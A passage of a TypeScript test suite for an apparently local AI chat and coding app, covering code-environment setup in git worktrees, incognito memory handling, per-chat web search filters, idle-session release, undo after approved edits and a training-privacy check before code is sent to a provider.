    const put = await server.app.inject({ method: "PUT", url: `/api/code-environment?folder=${encodeURIComponent(repo)}`, payload: { setup: "node -e \"require('fs').writeFileSync('ready.txt', process.env.GREETING)\"", actions: [{ name: "Dev", command: "npm run dev" }, { name: "", command: "x" }], env: { GREETING: "hi", "bad name": "x" } } });
    assert.deepEqual(put.json(), { setup: "node -e \"require('fs').writeFileSync('ready.txt', process.env.GREETING)\"", actions: [{ name: "Dev", command: "npm run dev" }], env: { GREETING: "hi" } });
    const c = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "code", workspace: repo, modelId: "fake/m", worktree: true } })).json() as { id: string; workspace: string; worktree?: { branch: string; path: string } };
    assert.ok(c.worktree && c.workspace === c.worktree.path && c.worktree.branch.startsWith("kesher/"));
    let env: { actions: string[]; setup: { status: string } | null } = { actions: [], setup: null };
    await until(async () => {
      env = (await server.app.inject({ method: "GET", url: `/api/conversations/${c.id}/environment` })).json() as typeof env;
      return env.setup?.status === "done" ? true : undefined;
    });
    assert.deepEqual(env.actions, ["Dev"]);
    assert.ok(ex(join(c.workspace, "ready.txt")), "setup ran in the worktree with the variable");
    assert.ok(!ex(join(repo, "ready.txt")), "the user's folder is untouched");
    // Work in it: an ordinary delete keeps the worktree; "remove" takes it.
    await server.app.inject({ method: "DELETE", url: `/api/conversations/${c.id}` });
    assert.ok(ex(c.workspace), "kept: it holds an untracked file");
    const d = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "code", workspace: repo, modelId: "fake/m", worktree: true } })).json() as { id: string; workspace: string };
    await until(async () => ((await server.app.inject({ method: "GET", url: `/api/conversations/${d.id}/environment` })).json() as typeof env).setup?.status === "done" ? true : undefined);
    await server.app.inject({ method: "DELETE", url: `/api/conversations/${d.id}?worktree=remove` });
    assert.ok(!ex(d.workspace), "removed when told");
    const plain = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "code", workspace: await mkdtemp(join(tmpdir(), "kesher-nogit-")), modelId: "fake/m", worktree: true } }));
    assert.equal(plain.statusCode, 400);
    assert.match((plain.json() as { error: string }).error, /not a git project/);
  } finally {
    await server.close();
  }
});

test("memory is filed after a turn (not in an incognito chat), and read into the next chat's prompt", async () => {
  const { server } = await setup();
  try {
    const c = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "chat", modelId: "fake/m" } })).json() as { id: string };
    await server.app.inject({ method: "POST", url: `/api/conversations/${c.id}/messages`, payload: { text: "I work at Acme as a game developer" } });
    const mem = await until(async () => {
      const d = (await server.app.inject({ method: "GET", url: "/api/memory" })).json() as { topics: Array<{ title: string; facts: Array<{ text: string; source: string }> }> };
      return d.topics.length ? d : undefined;
    }, 6000);
    assert.deepEqual(mem.topics.map((t) => [t.title, t.facts.map((f) => `${f.text}/${f.source}`)]), [["Work", ["Works at Acme/auto"]]]);
    assert.match(await server.services.memory.promptFor(null), /Works at Acme/);
    // Incognito: nothing filed, nothing read, and left out of search.
    await server.app.inject({ method: "POST", url: "/api/memory/reset" });
    const g = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "chat", modelId: "fake/m", incognito: true } })).json() as { id: string; incognito?: boolean };
    assert.equal(g.incognito, true);
    await server.app.inject({ method: "POST", url: `/api/conversations/${g.id}/messages`, payload: { text: "I work at Acme, the secret one" } });
    // flake-scan-ok: absence, nothing to poll for
    await new Promise((r) => setTimeout(r, 2500));
    assert.equal(((await server.app.inject({ method: "GET", url: "/api/memory" })).json() as { topics: unknown[] }).topics.length, 0);
    const hits = (await server.app.inject({ method: "GET", url: "/api/conversations/search?q=secret" })).json() as Array<{ id: string }>;
    assert.ok(!hits.some((h) => h.id === g.id));
  } finally {
    await server.close();
  }
});

test("a chat's web settings are checked when saved, and the globe's search shows as a step (with Sources)", async () => {
  const { server } = await setup();
  const real = globalThis.fetch;
  try {
    const c = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "chat", modelId: "fake/m" } })).json() as { id: string };
    const p = (await server.app.inject({ method: "PATCH", url: `/api/conversations/${c.id}`, payload: { web: { only: "https://www.Docs.Unity3d.com/x, not a site", never: ["pinterest.com"], depth: "huge" } } })).json() as { web?: unknown };
    assert.deepEqual(p.web, { only: ["docs.unity3d.com"], never: ["pinterest.com"] });
    globalThis.fetch = (async (url: string) =>
      String(url).includes("duckduckgo")
        ? new Response('<a class="result__a" href="https://docs.unity3d.com/a">Unity docs</a><a class="result__snippet">s</a><a class="result__a" href="https://pinterest.com/b">Pin</a>', { status: 200 })
        : real(url)) as typeof fetch;
    await server.app.inject({ method: "POST", url: `/api/conversations/${c.id}/messages`, payload: { text: "how do prefabs work", web: true } });
    const ev = await until(async () => {
      const r = (await server.app.inject({ method: "GET", url: `/api/conversations/${c.id}` })).json() as { events: Array<{ type: string; name?: string; output?: string }> };
      return r.events.find((e) => e.type === "tool_result" && e.name === "web_search");
    });
    assert.match(ev.output ?? "", /docs\.unity3d\.com/);
    assert.doesNotMatch(ev.output ?? "", /pinterest\.com\/b/, "the chat's 'never' applies to the globe's search");
    const cleared = (await server.app.inject({ method: "PATCH", url: `/api/conversations/${c.id}`, payload: { web: {} } })).json() as { web?: unknown };
    assert.equal(cleared.web, undefined);
  } finally {
    globalThis.fetch = real;
    await server.close();
  }
});

test("named environments: picked at the start of a code session; 'none' runs no setup", async () => {
  const { server } = await setup();
  const { runIn } = await import("./run-in.js");
  const { existsSync: ex } = await import("node:fs");
  const { writeFile: wf } = await import("node:fs/promises");
  const repo = await mkdtemp(join(tmpdir(), "kesher-named-"));
  const g = (args: string[]) => runIn(repo, "git", args, false);
  await g(["init", "-q", "-b", "main"]);
  await wf(join(repo, "a.txt"), "a\n");
  await g(["add", "."]);
  await g(["commit", "-qm", "first"]);
  try {
    assert.equal((await server.app.inject({ method: "PUT", url: "/api/code-environments/new", payload: { setup: "x" } })).statusCode, 400, "a name is needed");
    const e = (await server.app.inject({ method: "PUT", url: "/api/code-environments/new", payload: { name: "Full", setup: "node -e \"require('fs').writeFileSync('full.txt','1')\"", actions: [{ name: "Dev", command: "npm run dev" }] } })).json() as { id: string };
    await server.app.inject({ method: "PUT", url: `/api/code-environment?folder=${encodeURIComponent(repo)}`, payload: { setup: "node -e \"require('fs').writeFileSync('folder.txt','1')\"" } });
    const a = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "code", workspace: repo, modelId: "fake/m", worktree: true, environment: e.id } })).json() as { id: string; workspace: string };
    const env = await until(async () => {
      const r = (await server.app.inject({ method: "GET", url: `/api/conversations/${a.id}/environment` })).json() as { name: string | null; actions: string[]; setup: { status: string } | null };
      return r.setup?.status === "done" ? r : undefined;
    });
    assert.equal(env.name, "Full");
    assert.deepEqual(env.actions, ["Dev"]);
    assert.ok(ex(join(a.workspace, "full.txt")) && !ex(join(a.workspace, "folder.txt")), "the named environment's setup, not the folder's");
    const b = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "code", workspace: repo, modelId: "fake/m", worktree: true, environment: "none" } })).json() as { id: string };
    const envB = (await server.app.inject({ method: "GET", url: `/api/conversations/${b.id}/environment` })).json() as { setup: unknown; actions: string[] };
    assert.equal(envB.setup, null, "'none': no setup");
    assert.deepEqual(envB.actions, []);
    await server.app.inject({ method: "DELETE", url: `/api/code-environments/${e.id}` });
    assert.deepEqual((await server.app.inject({ method: "GET", url: "/api/code-environments" })).json(), []);
  } finally {
    await server.close();
  }
});

test("web filter: blocked sites join the chat's own, safe search, .onion only with Tor", async () => {
  const { withFilter } = await import("./conversations.js");
  assert.equal(withFilter(undefined, { safeSearch: "moderate", onion: false, blocked: [] }, false), undefined);
  assert.deepEqual(withFilter({ never: ["a.com"], depth: "deep" }, { safeSearch: "off", onion: true, blocked: ["b.com", "a.com"] }, true), { never: ["a.com", "b.com"], depth: "deep", safeSearch: "off", onion: true });
  assert.equal(withFilter(undefined, { safeSearch: "moderate", onion: true, blocked: [] }, false)?.onion, undefined, "no Tor, no .onion");
});

test("a voice turn without a small voice model asks the main model for a short spoken answer (that turn only)", async () => {
  const { server } = await setup();
  try {
    const c = (await server.app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "chat", modelId: "fake/m" } })).json() as { id: string };
    const answers = async (n: number) =>
      until(async () => {
        const d = (await server.app.inject({ method: "GET", url: `/api/conversations/${c.id}` })).json() as { events: Array<{ type: string; text?: string }>; session: { status: string } };
        const a = d.events.filter((e) => e.type === "assistant");
        return a.length === n && d.session.status === "idle" ? a.map((e) => e.text ?? "") : undefined;
      });
    await server.app.inject({ method: "POST", url: `/api/conversations/${c.id}/messages`, payload: { text: "what time is it", voice: true } });
    // The scripted model repeats what it got: the hint went with the message, hidden from the chat's own line.
    assert.match((await answers(1))[0]!, /Voice conversation: the user hears this answer read aloud/);
    await server.app.inject({ method: "POST", url: `/api/conversations/${c.id}/messages`, payload: { text: "and now typed" } });
    assert.doesNotMatch((await answers(2))[1]!, /Voice conversation/);
  } finally {
    await server.close();
  }
});

test("the team check: a chat's own choice beats the global setting", () => {
  assert.equal(debateOn(undefined, true), true);
  assert.equal(debateOn(undefined, false), false);
  assert.equal(debateOn("on", false), true);
  assert.equal(debateOn("off", true), false);
});

test("idle open chats are let go from memory; one that is watched, has a queue or an 'allow for this chat' stays", async () => {
  const { server, dataDir } = await setup();
  const app = server.app;
  const { conversations, library } = server.services;
  try {
    await app.inject({ method: "PUT", url: "/api/settings", payload: { activeModels: { chat: "fake/m" } } });
    const make = async (): Promise<string> => (await app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "chat" } })).json().id as string;
    const plain = await make();
    const watched = await make();
    const queued = await make();
    const allowed = await make();
    const read = await make();
    await app.inject({ method: "GET", url: `/api/conversations/${read}` });
    await app.inject({ method: "POST", url: `/api/conversations/${plain}/messages`, payload: { text: "hello there" } });
    await until(async () => (conversations.liveSession(plain)?.events.some((e) => e.type === "assistant") && !conversations.liveSession(plain)?.busy ? true : undefined));
    const before = (await app.inject({ method: "GET", url: `/api/conversations/${plain}` })).json();
    const off = () => undefined;
    (await conversations.open(watched))!.session.on("event", off);
    const q = (await conversations.open(queued))!.session;
    q.queued = [{ id: "q1", text: "later" }] as never;
    // "Allow for this chat" is kept in the session only.
    ((await conversations.open(allowed))!.session as unknown as { alwaysAllowed: Set<string> }).alwaysAllowed.add("run_command");
    await conversations.saveNow(plain);
    await until(async () => (conversations.releaseIdle().length === 0 ? true : undefined));
    // A chat that was only read goes after five minutes; one that ran a turn stays.
    const soon = conversations.releaseIdle(Date.now() + 6 * 60_000);
    assert.deepEqual(soon, [read]);
    const later = Date.now() + 31 * 60_000;
    const gone = await until(async () => {
      const g = conversations.releaseIdle(later);
      return g.includes(plain) ? g : undefined;
    });
    assert.ok(!gone.includes(watched), "someone is watching it");
    assert.ok(!gone.includes(queued), "a message waits in it");
    assert.ok(!gone.includes(allowed), "it holds an approval for this chat");
    assert.equal(conversations.liveSession(plain), undefined);
    // Opened again, it shows what it showed before.
    const after = (await app.inject({ method: "GET", url: `/api/conversations/${plain}` })).json();
    const { statusSince: _a, ...was } = before.session;
    const { statusSince: _b, ...is } = after.session;
    assert.deepEqual(is, was);
    assert.deepEqual(after.events, before.events);
    assert.equal(library.summary(plain)?.id, plain);
  } finally {
    await server.close();
    await rmRetry(dataDir);
  }
});

test("a finished task that edited a file and asked for approval is let go from memory; Undo, the chat and the model's history stay", async () => {
  const { server, dataDir } = await setup();
  const app = server.app;
  const { conversations } = server.services;
  try {
    await app.inject({ method: "PUT", url: "/api/settings", payload: { activeModels: { chat: "fake/m" } } });
    /** Runs one task (an approved file write) and then a second message, letting the chat go in between when asked. */
    const run = async (release: boolean) => {
      const ws = await mkdtemp(join(tmpdir(), "kesher-conv-ws-"));
      await writeFile(join(ws, "out.txt"), "before", "utf8");
      const id = (await app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "code", workspace: ws, mode: "ask" } })).json().id as string;
      await app.inject({ method: "POST", url: `/api/conversations/${id}/messages`, payload: { text: "please write the file" } });
      const requestId = await until(async () => conversations.liveSession(id)?.info().pendingApprovals[0]);
      conversations.liveSession(id)!.approve(requestId, "allow");
      await until(async () => (conversations.liveSession(id)?.events.some((e) => e.type === "receipt") && !conversations.liveSession(id)?.busy ? true : undefined));
      const shown = (await app.inject({ method: "GET", url: `/api/conversations/${id}` })).json();
      if (release) {
        await until(async () => (conversations.releaseIdle(Date.now() + 31 * 60_000).includes(id) ? true : undefined));
        assert.equal(conversations.liveSession(id), undefined);
      }
      const again = (await app.inject({ method: "GET", url: `/api/conversations/${id}` })).json();
      assert.deepEqual(again.events, shown.events);
      assert.equal(again.session.canUndo, true);
      const session = (await conversations.open(id))!.session;
      assert.equal(session.approvalOutcome(requestId), "allow");
      const from = asked.length;
      await app.inject({ method: "POST", url: `/api/conversations/${id}/messages`, payload: { text: "thanks" } });
      await until(async () => (asked.length > from && !session.busy ? true : undefined));
      // The two tasks differ only in their folder and the clock.
      const sent = JSON.stringify(asked[from]).replaceAll(JSON.stringify(ws).slice(1, -1), "WS").replace(/\d\d:\d\d/g, "TIME");
      assert.equal((await app.inject({ method: "POST", url: `/api/conversations/${id}/undo` })).statusCode, 200);
      assert.equal(await readFile(join(ws, "out.txt"), "utf8"), "before");
      await rmRetry(ws);
      return sent;
    };
    const kept = await run(false);
    assert.equal(await run(true), kept);
  } finally {
    await server.close();
    await rmRetry(dataDir);
  }
});

test("quick_ask from a code chat follows the folder's training answer", async () => {
  const { server } = await setup();
  const app = server.app;
  try {
    // A provider named like one that may train (shared training-risk.ts).
    await app.inject({ method: "POST", url: "/api/providers", payload: { id: "ghostcli", type: "scripted" } });
    const workspace = await mkdtemp(join(tmpdir(), "kesher-quick-"));
    server.services.config.privacy.codeToTraining = false;
    const id = ((await app.inject({ method: "POST", url: "/api/conversations", payload: { kind: "code", workspace, modelId: "fake/m" } })).json() as { id: string }).id;
    const run = async (n: number) => {
      await app.inject({ method: "POST", url: `/api/conversations/${id}/messages`, payload: { text: "quick ask ghostcli" } });
      return until(async () => {
        const c = (await app.inject({ method: "GET", url: `/api/conversations/${id}` })).json() as { events: Array<{ type: string; name?: string; output?: string }>; session: { status: string } };
        const results = c.events.filter((e) => e.type === "tool_result");
        return results.length === n && c.session.status === "idle" ? JSON.stringify(results.at(-1)) : undefined;
      });
    };
    const toGhost = () => asked.filter((m) => m.at(-1)?.content === "What does the code do?").length;
    assert.match(await run(1), /may train/);
    assert.equal(toGhost(), 0, "no answer yet: nothing is sent");
    server.services.config.privacy.codeFolders = { [codeFolderKey(workspace)]: true };
    assert.match(await run(2), /You said: What does the code do\?/);
    assert.equal(toGhost(), 1);
  } finally {
    await server.app.close();
  }
});
